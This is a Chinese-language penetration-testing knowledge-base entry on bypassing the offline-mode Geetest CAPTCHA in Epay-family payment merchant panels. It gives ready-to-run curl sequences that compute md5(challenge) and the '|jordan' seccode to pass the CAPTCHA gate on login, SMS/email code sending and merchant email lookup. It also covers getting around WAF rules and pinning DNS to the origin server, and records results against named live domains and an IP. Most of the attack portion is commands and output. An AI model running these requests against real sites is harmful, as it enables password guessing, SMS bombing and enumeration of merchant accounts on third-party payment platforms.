# Epay 族商户端：Geetest 降级为 offline 模式 → 验证码门可离线公式穿透（登录 / 发码 / 找回 / 账号存在性多面）

## 一句话

Epay 族（彩虹易支付及其白标衍生版，如「跨境易支付」「秋风支付」）商户端把 Geetest 降级为 **offline 模式**，服务端不具备真实人机校验能力。按 Geetest 官方离线公式：

```
geetest_validate = md5(challenge)
geetest_seccode  = "<同一个 md5 值>|jordan"
```

零图像识别、零滑块交互、零第三方打码，即可通验证码防护验证门，请求真实进入业务分支（口令比对 / 发码 / 账号存在性查询）。该缺陷在 PHP 面板（`/user/ajax.php`）与 Vue3 SPA（`/user/common/captcha` → `/user/auth/sendcode`）两种实现上都成立，属同一根因的实现无关面。

## offline 的两种等价表象（重要）

| 表象 | 实例 | 说明 |
|---|---|---|
| `gt` = `md5("123456")` = `e10adc3949ba59abbe56e057f20f883e` | A / B / C / E / F | Geetest SDK 默认占位常量 |
| `gt` = `""`（空串） | D | 服务端与极验云不通 / 未配置，SDK 走 offline 降级分支 |

判定统一看 **`success=0`**（`version=0` 可能不返回）。
⚠ **不要拿「gt 非空/等于常量」当成成立前提** —— 空串同样是 offline。这是本类目标最常见的假阴性来源（实例 D 正是空串）。

## 三种登录面形态（先分流，再谈绕过）

| 形态 | 档1（不带 geetest）| 档4（正确公式）| 结论 |
|---|---|---|---|
| A 验证码不参与 | 业务层文案 | 业务层文案（同 sha）| login 没走 verify_captcha |
| A2 真实校验可穿透 | 「验证失败，请重新验证」 | 业务层文案（**不同 sha**）| 等值比对被离线公式穿门 |
| A3 压根没装配 | 业务层文案 | 业务层文案（四档全同）| 前端 captcha_open=0，CSRF 也常被注释 |

**先跑档1，再决定要不要算 md5**。档1 落在业务层 = 直接判 A/A3；档1 落在验证码层才算 A2。

## 前置条件

- 零账号、零 Cookie（起步）；桌面 Chrome UA。
- **必须 `curl --noproxy '*'` 直连**（平台 mitm 代理对该族域名可能 TLS EOF / 改写响应，是最大假阴性来源）。
- **DNS 与源站不一致时必须 `--resolve <host>:443:<源站IP>` 钉源站**。实例 F（pay.dtyuedan.cn）公网 DNS → 156.253.107.41，该 IP 443 无响应（HTTP=000 / rc=7），真源站 81.71.88.37；不做这一步全程 000，会被误判成「目标打不开」。
- 同域 `Referer` + `Origin`；SPA 变体另需 `X-Requested-With: XMLHttpRequest`（缺则 403 / 12B `{"code":403}`；实例 F 缺 Referer 直接被前置 nginx 挡成 HTTP 403 / 9B 纯文本 `Forbidden`）。
- PHP 面板变体需先取 `csrf_token`（`GET /user/login.php` 或 `/user/findpwd.php`，与 PHPSESSID 绑定，需 cookie jar 成对使用）。**注意：A3 形态下 csrf_token 仍会下发，但服务端校验已被注释，取它只是为了请求形状完整。**
- 串行间隔 ≥2s；**授权约束**：口令类只允许弱凭据验证（≤50 次/入口、≤5 分钟），禁止字典式凭据复用验证与 DoS；发码只打自己的探针号码/邮箱。

## 判据（成立需同时满足）

1. `/captcha` 返回 `success=0`，且 `gt` 为常量 `e10adc3949ba59abbe56e057f20f883e` **或空串 `""`**（本地 `printf '123456' | md5sum` 可自验常量）；
2. 目标接口出现**文案层级翻转**：不带 `geetest_*` → 停在「验证失败，请重新验证 / 验证加载失败」类；带 offline 公式 → 翻转为业务层回执（用户名或密码不正确 / 短信发送失败 / 该邮箱未找到注册商户）；
3. 同一 challenge 的计算结果可重复使用，无需任何图像识别；
4. **同一 challenge、只改 validate 一个变量**时两档逐字节可分（阴性对照必须做，用来排除「无条件放行」假阳性）。

> ⚠ 判据 2 以**文案层级**为主判据，字节数只作同实例内的辅助二值（如实例 D 的 50B vs 80B）。不同实现体积不同（38→57B / 38→50B / 61B / 50→80B / 51→61B），**跨实现比体积必错**。

> ⚠ **档 1 与档 4 返回同一文案时，结论改写为「验证码压根没装配」（变体 A3），不是「绕过失败」**。判据是四档全部同 sha。此时不要再去猜公式。

## 变体 A：PHP 面板（/user/ajax.php，需 csrf_token）

### 0) 建会话 + 现取 csrf_token

```bash
H=https://<host>
curl -sk --noproxy '*' -c cj.txt "$H/user/findpwd.php" -o fp.html
CSRF=$(grep -oE 'name="csrf_token" value="[0-9a-f]{32}"' fp.html | grep -oE '[0-9a-f]{32}' | head -1)
# 登录页同样可取：curl -sk --noproxy '*' -c cj.txt "$H/user/login.php" -o lg.html
```

### 1) 登录接口（实例 A/B/E：验证码未参与 / 未装配）

```bash
curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/user/ajax.php?act=login" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/login.php" -H "Origin: $H" \
  --data 'type=1&user=admin&pass=admin&enc=0&csrf_token=<fresh>'
# 200 {"code":-1,"msg":"用户名或密码不正确！"} ← 请求体完全没有 geetest_* 却进到口令比对层
```

请求体**完全没有** `geetest_*` 却进到口令比对层，即该实现登录面验证码未参与。连续 8 次错口令无锁定 / 无 429 / 无验证码升级（受授权配额约束，勿扩大）。

### 2) 取挑战（offline 判定）

```bash
curl -sk --noproxy '*' -b cj.txt -X POST "$H/user/ajax.php?act=captcha" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/findpwd.php" -H "Origin: $H"
# 200 131B {"success":0,"gt":"e10adc3949ba59abbe56e057f20f883e","challenge":"<32hex>","new_captcha":true,"version":0}
```

### 3) 阴性基线 → 正控（两个发码通道）

```bash
CH=<challenge>; V=$(printf '%s' "$CH" | md5sum | cut -d' ' -f1); S="$V|jordan"

# 负基线：不带 geetest_*
curl -sk --noproxy '*' -b cj.txt -X POST "$H/user/ajax.php?act=sendcode" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/findpwd.php" -H "Origin: $H" \
  --data "type=phone&sendto=<probe-number>&csrf_token=$CSRF"
# 200 / 38B {"code":-1,"msg":"验证加载失败"}

# 正控：offline 公式
curl -sk --noproxy '*' -b cj.txt -X POST "$H/user/ajax.php?act=sendcode" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/findpwd.php" -H "Origin: $H" \
  --data "type=phone&sendto=<probe-number>&geetest_challenge=$CH&geetest_validate=$V&geetest_seccode=$S&csrf_token=$CSRF"
# 200 / 57B {"code":-1,"msg":"短信发送失败 "}（注意末尾空格）← 已进真实发码分支

# 第二通道：sendcode2（邮件）
curl -sk --noproxy '*' -b cj.txt -X POST "$H/user/ajax.php?act=sendcode2" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/findpwd.php" -H "Origin: $H" \
  --data "type=email&sendto=<probe@example.com>&geetest_challenge=$CH&geetest_validate=$V&geetest_seccode=$S&csrf_token=$CSRF"
# 200 / 50B {"code":-1,"msg":"该邮箱未找到注册商户"}（对照 38B）← 直达账号存在性查询层
```

### 4) 无频控

同会话同参数连发 2 次（间隔 2s）：逐字节相同、无 429、无锁定、challenge 不失效。

## 变体 A2：登录面验证码真实参与，offline 公式直接穿透（实例 D）

这是与变体 A 第 1 步**相反**的子形态：登录接口**确实**校验验证码，但校验逻辑是 offline 的 md5 等值比对，一次本地 md5 即可穿门。危害更高 —— 商户端唯一的自动化对抗手段完全失效，口令尝试零边际成本。

### 0) 会话 + csrf（与变体 A 同）

```bash
H=https://<host>
curl -sS -k --noproxy '*' -c cj.txt "$H/user/login.php" -o lg.html
CSRF=$(grep -oE 'name="csrf_token" value="[0-9a-f]{32}"' lg.html | grep -oE '[0-9a-f]{32}' | head -1)
# 200 / 7580B，title「登录 | <站点名>」，Set-Cookie: PHPSESSID=...
```

### 1) 取挑战（GT 空串形态，注意要带 Referer，否则 403 / 12B `{"code":403}`）

```bash
curl -sS -k --noproxy '*' -b cj.txt -c cj.txt \
  "$H/user/ajax.php?act=captcha&t=$(date +%s%3N)" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/login.php" -H "Origin: $H"
# 200 / 87B {"success":0,"gt":"","challenge":"<32hex>","new_captcha":true}
```

`gt=""` + `success=0` 即 Geetest SDK 官方 offline 降级分支（服务端与极验云不通/未配置）。该分支下 SDK 与服务端只用 `md5(challenge)` 与 `geetest_validate` 比对，`seccode` 签名不参与校验，无轨迹/难度判定。

### 2) 三档对照（这是本变体的核心判据，缺一不可）

```bash
CH=<challenge>
V=$(printf '%s' "$CH" | md5sum | cut -d' ' -f1)   # 402edb08... 之类
S="$V|jordan"

# 档1 负控：不带 geetest 三字段
curl -sS -k --noproxy '*' -b cj.txt -X POST "$H/user/ajax.php?act=login" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/login.php" -H "Origin: $H" \
  --data "type=1&user=admin@<domain>&pass=<probe-pass>&csrf_token=$CSRF"
# 期望 200 / 50B {"code":-1,"msg":"验证失败，请重新验证"}   ← 验证码门拦截

# 档2 正控：offline 公式 + 同一错误口令
curl -sS -k --noproxy '*' -b cj.txt -X POST "$H/user/ajax.php?act=login" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/login.php" -H "Origin: $H" \
  --data-urlencode "user=admin@<domain>" --data-urlencode "pass=<probe-pass>" \
  --data "type=1&csrf_token=$CSRF&geetest_challenge=$CH&geetest_validate=$V&geetest_seccode=$V%7Cjordan"
# 期望 200 / 80B {"code":-1,"msg":"用户名或密码不正确！"}   ← 已越验证码门，进真实口令校验

# 档3 错误公式：VW=md5(gt+challenge) 或任意随机 md5 → 应回到「验证失败，请重新验证」（证明是等值比对）
```

两态文案明确二分（「验证失败，请重新验证」 vs 「用户名或密码不正确！」）= 不是同一兜底文案，判据成立。

### 3) challenge 复用

同一组 challenge / validate / seccode 换另一个账号口令再提交 → 仍返回 80B「用户名或密码不正确！」。验证码一次性假设不成立，取得一次 challenge 后即可无限次提交口令尝试。

### 4) WAF 边界（务必先排除，否则误判为"绕过失败"）

实例 D 目标前置宝塔 WAF，弱凭据验证字典规则命中即拦：

```
POST /user/ajax.php?act=login  body 含 user=admin&pass=admin
→ HTTP 403 / 1126B / title「网站防火墙」
```

换非字典字面量组合（如带域名前缀的账号 + 随机强口令）则正常返回口令判定。
**判读**：403「网站防火墙」= WAF 层拦截，不是验证码门也不是口令门；此时应换凭据字面量后重测，而不是判定本条不成立。

## 变体 A3：登录面压根没装极验 —— captcha_open=0 + CSRF 校验被注释（实例 E）

**这是第三种形态，与 A2 恰恰相反**：不是「装了但能穿」，而是「根本没装」。
在本形态下四档公式全部同形，**不要**把它误记成「A2 的绕过失败」。

### 0) 判据：先看前端变量，不看请求

```bash
curl -sS -k --noproxy '*' "https://<host>/user/login.php" -o lg.html
grep -oE 'var captcha_open *= *[0-9]+' lg.html       # ⇒ var captcha_open = 0;
grep -c 'id="captcha"' lg.html                       # ⇒ 0
```

页面里 `captcha_open` 的赋值逻辑是 `if ($("#captcha").length > 0) captcha_open = 1;`。
**容器不存在 ⇒ 变量恒 0 ⇒ 前端从不请求 `act=captcha`、从不 `initGeetest`、提交时 `$.captchaResult` 恒 `undefined`、body 里永远没有 `geetest_*`。**

### 1) 四档实测（决定性：四档同 sha）

```bash
# 档1 完全不带 geetest_*
# 档2 错误公式   VW=md5(gt+challenge)
# 档3 无关随机 32hex
# 档4 正确公式   V=md5(challenge) ; seccode = "$V|jordan"
# 全部 → HTTP 200 / 80B / {"code":-1,"msg":"用户名或密码不正确！"}（逐字节相同）
```

**判读**：四档没有任何分叉 ⇒ 验证码字段即便被携带也**不被消费**，同时**反证不存在 md5 等值比对这一层**。
这与 A2 的「档1 50B「验证失败，请重新验证」/ 档4 80B「用户名或密码不正确！」」两态二分形成鲜明对照 —— 两者必须区分记录。

### 2) 服务端印证（源码级，可选）

同版源码 `user/ajax.php`：

```php
// :52  CSRF 校验整行被注释 —— 登录无 CSRF 前置
//if(!$_POST['csrf_token'] || $_POST['csrf_token']!=$_SESSION['csrf_token'])exit('{"code":-1,"msg":"CSRF TOKEN ERROR"}');

// :55-58  验证码开关分支，而页面 captcha_open=0 ⇒ 该分支永不进入
if($conf['captcha_open_login']==1){
    if(!isset($_SESSION['gtserver']))exit('{"code":-1,"msg":"验证加载失败"}');
    if(!verify_captcha())exit('{"code":-1,"msg":"验证失败，请重新验证"}');
}

// :66  type 降级真实存在（手机号登录须 11 位）
if($type==1 && is_numeric($user) && strlen($user)<=6)$type=0;
```

`includes/functions.php` 的 `verify_captcha()` 在 `captcha_version!=1 && $_SESSION['gtserver']!=1` 时走 `$GtSdk->fail_validate(...)`（failback 分支只做 `md5(challenge)` 等值比对）—— 这解释了 A2，而 A3 的 `captcha_open_login=0` 让这条路径根本不执行。

### 3) 同文件反证（证明 gtserver 机制本身可用）

同一个 `user/ajax.php` 的 `act=sendcode2`（:370-371）在**不带任何 geetest_*** 时确实返回
`200 / 38B {"code":-1,"msg":"验证加载失败"}` ⇒ `gtserver` / `verify_captcha()` 机制本身工作正常，
**只是 login 没装配**。这是「没装」而非「绕过」的铁证，也是本条与「验证码不参与」类结论的分界点。

### 4) 双域同构

`pay.bei-bei.com`（login.php 6914B）与 `pay.bei-bei.shop`（login.php 8028B）两侧
`var captcha_open = 0;`、`#captcha` 计数 0、三档 POST 全部 200/80B「用户名或密码不正确！」，
`sysinfo` 的 `public_key` 逐字节相同 ⇒ 同一 epay install 的多 vhost。**换域名不等于换实现**，一次判定可覆盖同 install 全部域名。

### 5) 危害换算

登录面无验证码、无 CSRF、无锁定（需另行验证锁定）⇒ 口令尝试零边际成本，任何账号口令一旦落在弱凭据验证/复用口令集合内即可直接拿到商户后台（商户后台持有 epay key / 订单 / 结算数据）。这也是本形态与 A2 的实际差别：A2 还需一次 md5 计算，A3 连这一步都省了。

## 变体 B：Vue3 SPA 变体（JSON API，无 csrf_token）

实现差异：API 前缀 `/user/`，请求体为 JSON，全部请求必须带 `X-Requested-With: XMLHttpRequest` + 同域 `Referer`/`Origin`（否则 403 / 9B；实例 F 缺 Referer 直接是 nginx 层 9B 纯文本 `Forbidden`）。

架构判定（一发，先做）：`GET /user/` 返回 `<div id="app"></div>` + `static/assets/index-<hash>.js` ⇒ SPA 变体，老模板 `/user/ajax.php?act=*`、`/user/openid.php` 全部 404（2020B 中文 404 页），**别再按变体 A 打**。真实接口清单从主 JS 提：`grep -oE 'url:"[^"]{2,60}"' main.js | sort -u`（实测含 GET `auth/sysinfo` `auth/checkLogin` `common/captcha` `account/userinfo`；POST `auth/login` `auth/reg` `auth/findpwd` `auth/sendcode` `auth/connect` `auth/logout` `auth/totp`）。

### 0) 取挑战（零凭据）

```bash
H=https://<spa-host>
curl -sS -k --noproxy '*' -c cj.txt "$H/user/common/captcha" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" -H "Origin: $H"
# 200 / 162B；Set-Cookie: PHPSESSID=<32hex>
# {"code":200,"msg":"ok","data":{"success":0,"version":0,"new_captcha":true,
#   "gt":"e10adc3949ba59abbe56e057f20f883e","challenge":"<32hex>"}}
```

`success=0` + `version=0` 即 offline 降级；`gt=md5("123456")` 是 SDK 公开占位常量，**本地即可判定该实例不做真实人机验证**（无需先打业务接口）。

### 1) 离线公式穿透发码闸门（type=reg）

```bash
CH=<challenge>; V=$(printf '%s' "$CH" | md5sum | cut -d' ' -f1); S="$V|jordan"
curl -sS -k --noproxy '*' -b cj.txt -X POST "$H/user/auth/sendcode" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/" -H "Origin: $H" \
  -d "{\"type\":\"reg\",\"sendto\":\"<自己的探针邮箱>\",\"verifytype\":\"email\",\"geetest_challenge\":\"$CH\",\"geetest_validate\":\"$V\",\"geetest_seccode\":\"$S\"}"
# 200 / 61B {"code":400,"msg":"短信发送失败 未开启短信发送"}；响应头回写同一 PHPSESSID（会话未轮换）
```

判读：失败原因落在**短信通道未开启**（通道层），而非验证码层拒绝 ⇒ 已越闸。若短信通道开启，此处即为真实发码。

**必做阴性对照**（同一 challenge、唯一变量 validate）：`geetest_validate=deadbeef…×32` → `200 / 51B {"code":400,"msg":"验证失败，请重新验证"}`。缺这一发无法排除「无条件放行」，两档逐字节可分才坐实是等值比对。

### 1.5) type=find 分支：越门即得商户邮箱存在性 oracle（实例 F 新增）

`/user/auth/sendcode` 的 `type` 字段决定业务分支。`type=find`（找回商户）在验证码门之后**直接按邮箱查 `pre_user` 表**并回显命中与否：

```bash
CH=<新challenge>; V=$(printf '%s' "$CH" | md5sum | cut -d' ' -f1)
curl -sS -k --noproxy '*' -X POST "$H/user/auth/sendcode" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/user/" -H "Origin: $H" \
  -d "{\"type\":\"find\",\"sendto\":\"<自己的探针邮箱>\",\"verifytype\":\"email\",\"geetest_challenge\":\"$CH\",\"geetest_validate\":\"$V\",\"geetest_seccode\":\"$V|jordan\"}"
# 200 / 51B {"code":400,"msg":"该邮箱未找到注册商户"}   ← 已进 pre_user 查询层
# 对照：同接口不带 geetest_* → 200 / 39B {"code":400,"msg":"验证加载失败"}
```

**双态判据（两发定型）**：
- `39B「验证加载失败」` = `verify_captcha` 前置的 `$_SESSION['gtserver']` 检查拦住，请求**没进业务层**；
- `51B「该邮箱未找到注册商户」` = 已越门，进 `pre_user` 按邮箱查询分支，负样本侧坐实；
- 两态文案不同 ⇒ 门确实存在且被本绕过穿透，**不是「接口本来就不要验证码」**（后者两发会同形，属变体 A3 思路）。

收益换算：匿名者零成本、零求解、可脚本化地对任意邮箱判定「是否为本平台注册商户」，构成商户邮箱枚举面（为后续弱凭据验证/口令喷洒提供合法账号集）。**红线：只打自有探针邮箱，不枚举他人标识；正样本分支不测，故本条目只主张「负样本侧 oracle 成立」。**

### 2) 配套资产面（同批零凭据可得）

```bash
curl -sS -k --noproxy '*' "$H/user/auth/sysinfo" -H 'X-Requested-With: XMLHttpRequest'
# reg:true（注册开放）、captcha_open_login:false（登录无图形码）、totp_open:false（无 TOTP）、login_key:true
```

⇒「注册开放 + 登录无图形码 + 无 TOTP + 验证码可离线公式绕过」四者叠加，商户口令面一旦可得即无任何自动化阻力。
该接口的访问控制只做同域 `Referer` 字符串比对（Origin / XHR / 会话均不参与），拒绝形态两档：9B text/plain（nginx）/ 30B `{"code":403}`（PHP）—— 详见 kb#28400。

### 3) 越门之后的实际边界（如实收窄，实例 F）

- 越门 ≠ 拿到账号。`type=reg` 的验证码固定走短信通道，若该实例未开短信（实例 F 5 发全为 61B），则注册流程仍无法完成；
- 商户会话相关接口 `/user/account/{editRemainMoney,resetKey,apiinfo,settings}` 在无会话时全部 401 `login required` ⇒ 结论应记为「未取得立足点无法判定」，**不是「已证否」**；
- 因此本变体的可主张危害是「验证码防护整体失效 + 账号/商户邮箱存在性 oracle + 发码通道可被自动化调用」，不宜直接写「账号接管」。

## 四档标准判定（建议固化为本类目标的固定动作）

| 档 | 请求 | 期望（越闸成立时） |
|---|---|---|
| 1 | 缺全部 `geetest_*` | 停在验证码层文案（「验证失败，请重新验证」/「验证加载失败」）；SPA 变体可能直接 500 抛 `md5(): Passing null to parameter`（= 服务端确实在拿 challenge 做 md5 的铁证）。**若这里就返回业务层文案 ⇒ 直接判 A/A3，跳到前端变量判据** |
| 2 | 错误公式 `md5(gt+challenge)` | 回到验证码层文案 |
| 3 | 无关随机 md5 | 与档 2 **逐字节同 sha**（证明是等值比对，不是字段非空检查） |
| 4 | 正确公式 `md5(challenge)` + `\|jordan` | 翻转为业务层文案（口令判定 / 短信发送失败 / 该邮箱未找到注册商户） |
| 5 | 与档 4 逐字节重放 | 同 sha（证明 challenge 无一次性、无频控） |

A2 判据：四档出现**至少三个不同 sha**（档1/2/3 同 sha，档4 独立）。
A3 判据：四档**全部同 sha** ⇒ 验证码未装配。
两者都不能写「绕过失败」。

## 失败时的常见原因

1. **用 GET 打 `act=login` / `sendcode`**：这些接口要 POST；405/400 不代表不存在。（但 `act=captcha` 在部分实现上 GET 可用。）
2. **缺 `X-Requested-With` / `Referer` / `Origin`**：被 `checkRefererHost()` 或入口层拒绝，回 12B `{"code":403}` 或 9B 纯文本 `Forbidden`（nginx）—— 这是门控拒绝，不是验证码结论。
3. **`csrf_token` 过期或跨 session**：PHP 面板每个会话重新取，`-c/-b` 成对使用同一个 cookie jar。
4. **看到 `gt` 为空串就判"不支持 offline"**：错。空串是第二种 offline 表象（实例 D）。
5. **不是 offline 模式（`success=1` 且 gt 为正常 32hex 极验 id）**：md5(challenge) 公式**不适用**，需按真实滑块处理，本条不成立 —— 不要硬套。
6. **走了平台代理**：TLS/响应被改写 → 全阴性假结论；先 `--noproxy '*'` 直连复核。
7. **DNS 解析到失效 A 记录**：实例 F 公网 DNS 156.253.107.41 的 443 无响应（rc=7 / HTTP=000），必须 `--resolve <host>:443:<源站IP>`；否则会被误判成「目标下线」。
8. **把「短信发送失败」「用户名或密码不正确」当成本条不成立**：这些恰恰是越闸证据；只有停在「验证失败，请重新验证 / 验证加载失败」才是未过闸。
9. **用错公式**：`md5(gt + challenge)` 会返回「验证失败，请重新验证」——那是另一族的错公式，别混淆。
10. **体积当硬判据**：不同实现体积不同（38/50/57/61/80B）。同实例内可用来二分，跨实现必错。
11. **撞上 WAF 弱凭据验证规则**（如宝塔：`user=admin&pass=admin` → 403「网站防火墙」）：这是 WAF 层，不是验证码/口令层；换字面量重测。
12. **四档全同就以为「绕过失败」**：先跑变体 A3 的前端判据（`captcha_open`、`#captcha` 计数）；全同 = 没装配，属 A3，结论应记为「验证码未参与」而非「击穿失败」。
13. **只测一个域名就下结论**：同 install 的多 vhost（如 .com / .shop）必须各测一遍，`sysinfo.public_key` 相同只能说明同 install，不能说明前端配置相同。
14. **把 39B「验证加载失败」当成「接口不存在 / 无验证码」**：它恰恰是 `gtserver` 门存在的证据；补上 offline 公式应翻转为业务层文案（实例 F：39B → 51B）。若补公式后仍 39B，说明公式或参数名（`geetest_challenge/validate/seccode`）写错，而不是漏洞不成立。
15. **把 `type=find` 的 51B「该邮箱未找到注册商户」当作「查无此接口」**：这是**越门成功**的业务回执；只有 39B「验证加载失败」才是未过闸。

## 影响边界（如实收窄）

- 已验证危害面：**验证码防护整体失效** —— 登录面可自动化尝试口令（实例 D：登录面验证码真实参与但被穿透，且 challenge 可重放无频控；实例 E：登录面根本没装，零验证码零 CSRF）、短信/邮件轰炸、`sendcode`/`sendcode2` 的账号/商户邮箱存在性 oracle（实例 F：`type=find` 39B/51B 双态）。
- 各实例均未真正收到短信/邮件、未取得任何验证码、未执行改密、未修改既有口令，**故不主张账号接管**。
- 实例 F 频控：`/user/auth/sendcode` 共 5 发（reg/find 多 type）全 200、无 429、无 Retry-After；**样本量小，只陈述「未观察到」，不主张无限次**。
- 实例 F 越门后仍拿不到会话（短信通道未开 → 注册走不完；account/* 全 401）⇒ 记为「未取得立足点无法判定」，不是「已证否」。
- 实例 C 未补发同实例阴性基线时，结论为三连判据 + 姊妹实例同源机理推断；实例 D 已补齐双态对照，机理闭环；实例 E 已补齐四档同形 + 前端变量 + 源码三面印证；实例 F 已补齐「同一 challenge 只改 validate」的阴性对照 + `type=find` 双态对照。
- **证伪条件**：同参数去掉 `geetest_*` 后仍返回同一业务层文案（而非验证码层文案）⇒ 该实例的「验证码门」本就不存在（变体 A3），结论需改写为「未装配」而非「可绕过」。

## 实例记录

| 实例 | 目标 | 实现 | 关键证据 |
|---|---|---|---|
| A | pay.ai-airdrop.com | PHP 面板 | login 无 geetest 仍进口令比对；8 次无锁定；captcha `gt=e10adc...`/`version=0`；`md5(challenge)` 过 sendcode 得「短信发送失败 」；`md5(gt+challenge)` 返回「验证失败，请重新验证」 |
| B | pay.bei-bei.com | PHP 面板 | findpwd 取 csrf → captcha 131B（version=0/success=0/gt=e10adc...）→ sendcode 38B→**57B「短信发送失败 」**；sendcode2 38B→**50B「该邮箱未找到注册商户」**；同会话连发 2 次逐字节相同、无 429/无锁定 |
| C | fe.i6ls.com | Vue3 SPA（JSON /user/） | `/user/common/captcha` success=0/version=0/gt=e10adc...；缺参 sendcode → **500/100B `md5(): Passing null to parameter`**（逻辑暴露）；错误公式 51B「验证失败，请重新验证」与随机值逐字节同 sha；正确公式 → **61B「短信发送失败 未开启短信发送」**；同参数重放同 sha；sysinfo reg:true / captcha_open_login:false / totp_open:false |
| D | ez.cbshs.com（跨境易支付） | PHP 面板（登录面真实校验 = A2） | login.php csrf_token+PHPSESSID；`act=captcha` → **200/87B `{"success":0,"gt":"","challenge":"<32hex>"}`（gt 空串形态）**；不带 geetest → **50B「验证失败，请重新验证」**；`md5(challenge)|jordan` → **80B「用户名或密码不正确！」**（越闸，进口令校验）；同 challenge 换账号口令重放仍 80B（可无限复用）；WAF：`user=admin&pass=admin` → 403/1126B「网站防火墙」 |
| E | pay.bei-bei.com + pay.bei-bei.shop（同 install 双 vhost） | PHP 面板（**登录面压根没装 = A3**） | login.php 6914B/8028B，页内 `var captcha_open = 0;`、`id="captcha"` 计数 0；`act=captcha` 仍回 131B `gt=e10adc...`/`version=0`（SDK 在，但前端不请求）；四档（无/错公式/随机/正确公式）**全部 200/80B「用户名或密码不正确！」逐字节相同** ⇒ 反证无 md5 等值比对层；源码 `:52` CSRF 校验整行注释、`:55` 的 `captcha_open_login` 分支不进；同文件 `act=sendcode2` 不带 geetest → 200/38B「验证加载失败」⇒ 机制本身可用，只是 login 未装配 |
| **F** | **pay.dtyuedan.cn（源站 81.71.88.37，DNS 156.253.107.41 不可达）** | **Vue3 SPA（变体 B，`type=find` 分支）** | `/user/common/captcha` **200/162B** `{"code":200,"msg":"ok","data":{"success":0,"gt":"e10adc3949ba59abbe56e057f20f883e","challenge":"59ec6e97…","new_captcha":true,"version":0}}`；同一 challenge 下 `validate=deadbeef×32` → **200/51B「验证失败，请重新验证」**（阴性对照），`validate=md5(challenge)=3a53b1bf…` → **200/61B「短信发送失败 未开启短信发送」**（越闸）；`type=find` + 公式 → **200/51B「该邮箱未找到注册商户」**，不带 geetest → **200/39B「验证加载失败」** ⇒ 门存在且被穿透；5 发全 200 无 429；越门后 account/* 全 401（未取得立足点，非已证否）。原文落盘 `/root/artex/data/tasks/216/i137182/` |